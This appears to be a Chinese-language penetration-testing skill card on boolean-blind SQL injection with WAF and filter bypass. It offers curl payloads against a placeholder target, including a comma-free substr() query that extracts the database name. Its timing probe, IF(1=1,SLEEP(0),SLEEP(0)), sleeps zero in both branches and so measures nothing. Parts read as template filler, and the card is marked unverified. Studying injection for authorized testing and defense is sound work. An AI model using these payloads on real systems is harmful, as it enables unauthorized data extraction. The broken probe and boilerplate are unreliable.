---
title: "SQL 注入：布尔盲注"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,布尔盲注,next-gen,appsec,sqli-blind-bool-bypass,md,布尔盲注｜web应用安全·绕过阶段｜sql,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-blind-bool-bypass.md"
---

# SQL 注入：布尔盲注

> 域：Web应用安全 · 阶段：绕过 · 难度：入门
> 定位：SQL 注入：布尔盲注 —— 过滤/WAF 绕过

## 目标与场景
无回显时靠页面真/假差异逐位取数；重点是构造稳定布尔条件与自动化加速。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 页面无差异：改用 Content-Length / 响应时间二元特征
curl -s 'http://target/item?id=1 AND IF(1=1,SLEEP(0),SLEEP(0))' -o /dev/null -w '%{time_total}\n'
# 过滤逗号：substr(a FROM b FOR c) 语法
curl -s "http://target/item?id=1 AND ascii(substr(database() FROM 1 FOR 1))>100"
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-blind-bool
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
